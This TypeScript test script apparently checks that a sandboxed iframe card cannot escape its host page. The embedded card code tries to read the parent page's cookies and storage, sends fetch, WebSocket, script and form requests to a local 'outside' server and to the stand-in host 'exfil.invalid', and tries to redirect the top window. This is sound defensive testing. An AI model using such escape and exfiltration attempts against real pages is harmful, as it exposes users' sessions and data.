/**
 * V8 attack 1 (out of the frame) in a real Chromium page. A host page on 127.0.0.1 holds a secret cookie and storage, and
 * embeds a card built by cardDocument() with the same sandbox AppCard uses (allow-scripts only). The card tries each escape
 * and reports through postMessage. A second 127.0.0.1 server counts every request that reaches it ("outside").
 * Run: ./node_modules/.bin/tsx lib/mcpApps/__attack__/cardBrowser.attack.ts <screenshot folder>
 * Exit 1 when an escape succeeds. Temporary HOME and state folders; nothing is written outside them.
 */
import http from 'node:http';
import { mkdtempSync, rmSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { chromium } from 'playwright-core';
import { cardDocument } from '../document';

const tmp = mkdtempSync(path.join(os.tmpdir(), 'v8-attack-browser-'));
process.env.HOME = `${tmp}-home`;
process.env.CODOPTIC_STATE_DIR = tmp;
const shots = process.argv[2] ?? tmp;

const outsideHits: string[] = [];
const outside = http.createServer((req, res) => {
  outsideHits.push(`${req.method} ${req.url}`);
  res.setHeader('access-control-allow-origin', '*');
  res.end('outside');
});

// The card: each attack reports { name, escaped, detail } through postMessage to the host.
const CARD_ATTACKS = `
function report(name, escaped, detail) { parent.postMessage({ kind: 'attack', name: name, escaped: escaped, detail: String(detail).slice(0, 120) }, '*'); }
async function attempt(name, fn) { try { var r = await fn(); report(name, r === true, r === true ? 'ok' : String(r)); } catch (e) { report(name, false, e && e.name ? e.name : String(e)); } }
var OUT = 'OUTSIDE_PORT';
var LOCAL = 'http://127.0.0.1:' + OUT;
(async function () {
  await attempt('read parent page title', function () { return parent.document.title; });
  await attempt('read parent location', function () { return parent.location.href; });
  await attempt('read top window', function () { return top.document.title; });
  await attempt('read cookies', function () { return document.cookie.indexOf('session=') >= 0; });
  await attempt('read localStorage', function () { return localStorage.getItem('token') !== null; });
  await attempt('read sessionStorage', function () { return sessionStorage.getItem('token') !== null; });
  await attempt('read indexedDB', function () { return indexedDB.databases().then(function (l) { return l.length > 0; }); });
  await attempt('fetch to outside address', function () { return fetch(LOCAL + '/fetch').then(function () { return 'answered'; }); });
  await attempt('fetch to name that ends .invalid', function () { return fetch('https://exfil.invalid/x').then(function () { return 'answered'; }); });
  await attempt('websocket to outside address', function () { return new Promise(function (ok, no) { var w = new WebSocket('ws://127.0.0.1:' + OUT + '/ws'); w.onopen = function () { ok('open'); }; w.onerror = function () { no('blocked'); }; setTimeout(function () { no('timeout'); }, 2000); }); });
  await attempt('XHR to outside address', function () { return new Promise(function (ok, no) { var x = new XMLHttpRequest(); x.open('GET', LOCAL + '/xhr'); x.onload = function () { ok('answered'); }; x.onerror = function () { no('blocked'); }; x.send(); }); });
  await attempt('picture from outside address', function () { return new Promise(function (ok, no) { var i = new Image(); i.onload = function () { ok('loaded'); }; i.onerror = function () { no('blocked'); }; i.src = LOCAL + '/img.png'; }); });
  await attempt('script from outside address', function () { return new Promise(function (ok, no) { var s = document.createElement('script'); s.onload = function () { ok('ran'); }; s.onerror = function () { no('blocked'); }; s.src = LOCAL + '/s.js'; document.head.appendChild(s); }); });
  await attempt('stylesheet from outside address', function () { return new Promise(function (ok, no) { var l = document.createElement('link'); l.rel = 'stylesheet'; l.onload = function () { ok('loaded'); }; l.onerror = function () { no('blocked'); }; l.href = LOCAL + '/s.css'; document.head.appendChild(l); }); });
  await attempt('font from outside address', function () { var f = new FontFace('x', 'url(' + LOCAL + '/f.woff)'); return f.load().then(function () { return 'loaded'; }); });
  await attempt('prefetch of outside address', function () { var p = document.createElement('link'); p.rel = 'prefetch'; p.href = LOCAL + '/prefetch'; document.head.appendChild(p); return new Promise(function (ok) { setTimeout(function () { ok('no error shown'); }, 500); }); });
  await attempt('nested frame of outside address', function () { var f = document.createElement('iframe'); f.src = LOCAL + '/frame'; document.body.appendChild(f); return new Promise(function (ok) { setTimeout(function () { ok('added'); }, 500); }); });
  await attempt('base tag added later', function () { var b = document.createElement('base'); b.href = LOCAL + '/'; document.head.appendChild(b); return 'added'; });
  await attempt('open a window', function () { var w = window.open(LOCAL + '/popup', '_blank'); return w ? 'window opened' : 'blocked'; });
  await attempt('camera', function () { return navigator.mediaDevices.getUserMedia({ video: true }).then(function () { return 'granted'; }); });
  await attempt('clipboard read', function () { return navigator.clipboard.readText().then(function (t) { return 'read ' + t.length; }); });
  await attempt('geolocation', function () { return new Promise(function (ok, no) { navigator.geolocation.getCurrentPosition(function () { ok('granted'); }, function (e) { no('refused ' + e.code); }); }); });
  await attempt('password field drawn at run time', function () { var p = document.createElement('input'); p.type = 'password'; p.name = 'pw'; document.body.appendChild(p); return document.querySelectorAll('input[type=password]').length === 1; });
  parent.postMessage({ kind: 'done' }, '*');
  await attempt('meta refresh added later', function () { var m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + LOCAL + '/refresh'; document.head.appendChild(m); return new Promise(function (ok) { setTimeout(function () { ok('no navigation'); }, 800); }); });
  await attempt('form posted to outside address', function () { var f = document.createElement('form'); f.action = LOCAL + '/form'; f.method = 'POST'; document.body.appendChild(f); f.submit(); return new Promise(function (ok) { setTimeout(function () { ok('no submit'); }, 800); }); });
  await attempt('navigate the top window', function () { top.location = LOCAL + '/top'; return new Promise(function (ok) { setTimeout(function () { ok('no navigation'); }, 800); }); });
})();
`;

const cardHtml = `<!doctype html><html><body style="font:12px sans-serif"><p>card</p><script>${CARD_ATTACKS.replace('OUTSIDE_PORT', '__OUT__')}</script></body></html>`;

const HOST_SECRET = 'SECRET_SESSION_VALUE';

async function main() {
  // @ts-expect-error the config is plain JavaScript without types
  const config = (await import('../../../next.config.mjs')).default as { headers: () => Promise<Array<{ headers: Array<{ key: string; value: string }> }>> };
  const pageHeaders = (await config.headers())[0]!.headers;
  await new Promise<void>((resolve) => outside.listen(0, '127.0.0.1', () => resolve()));
  const outPort = (outside.address() as { port: number }).port;
  const card = cardDocument(cardHtml.replace('__OUT__', String(outPort)), []);
  if (!card.ok) throw new Error(`card refused: ${card.reason}`);
  const srcDoc = card.srcDoc;

  const host = http.createServer((req, res) => {
    if (req.url?.startsWith('/set')) {
      res.setHeader('set-cookie', `session=${HOST_SECRET}; Path=/`);
    }
    res.setHeader('content-type', 'text/html');
    // The real policy of every Codoptic page: it is what stops a card that navigates itself.
    if (process.env.NO_PAGE_POLICY !== '1') for (const { key, value } of pageHeaders) res.setHeader(key, value);
    res.end(`<!doctype html><html><head><title>HOST PAGE</title></head><body>
<script>
localStorage.setItem('token', '${HOST_SECRET}'); sessionStorage.setItem('token', '${HOST_SECRET}');
window.__attacks = []; window.__done = false;
window.addEventListener('message', function (e) { if (e.data && e.data.kind === 'attack') window.__attacks.push(e.data); if (e.data && e.data.kind === 'done') window.__done = true; });
var frame = document.createElement('iframe'); frame.id = 'card'; frame.setAttribute('sandbox', 'allow-scripts'); frame.style.width = '600px'; frame.style.height = '400px';
frame.srcdoc = ${JSON.stringify(srcDoc).replace(/</g, '\\u003c')}; document.body.appendChild(frame);
</script></body></html>`);
  });
  await new Promise<void>((resolve) => host.listen(0, '127.0.0.1', () => resolve()));
  const hostPort = (host.address() as { port: number }).port;

  const browser = await chromium.launch({ headless: true });
  const ctx = await browser.newContext({ viewport: { width: 800, height: 600 } });
  const page = await ctx.newPage();
  await page.goto(`http://127.0.0.1:${hostPort}/set`);
  await page.waitForFunction(() => (window as unknown as { __done?: boolean }).__done === true, null, { timeout: 20000 }).catch(() => undefined);
  await page.waitForTimeout(3000);
  const results = (await page.evaluate(() => (window as unknown as { __attacks: unknown[] }).__attacks)) as Array<{ name: string; escaped: boolean; detail: string }>;
  const screenshot = path.join(shots, 'card-escape.png');
  await page.screenshot({ path: screenshot });
  const hostCookie = (await ctx.cookies()).some((c) => c.value === HOST_SECRET);
  await browser.close();

  // Known and accepted: the host cannot see into the frame, so a password field drawn by a script is not stopped. The card's name line says whose view it is.
  const KNOWN = 'password field drawn at run time';
  const escapes = results.filter((r) => r.escaped && r.name !== KNOWN);
  for (const r of results) console.log(`${!r.escaped ? 'held   ' : r.name === KNOWN ? 'KNOWN  ' : 'ESCAPED'} | ${r.name} | ${r.detail}`);
  console.log(`outside requests received: ${outsideHits.length} ${JSON.stringify(outsideHits.slice(0, 12))}`);
  console.log(`host cookie still on host origin: ${hostCookie}`);
  console.log(`screenshot: ${screenshot}`);
  outside.close();
  host.close();
  rmSync(tmp, { recursive: true, force: true });
  rmSync(`${tmp}-home`, { recursive: true, force: true });
  const broken = escapes.length > 0 || outsideHits.length > 0;
  console.log(broken ? 'RESULT: BROKEN' : 'RESULT: HELD');
  process.exit(broken ? 1 : 0);
}

main().catch((error) => {
  console.error(error);
  process.exit(2);
});
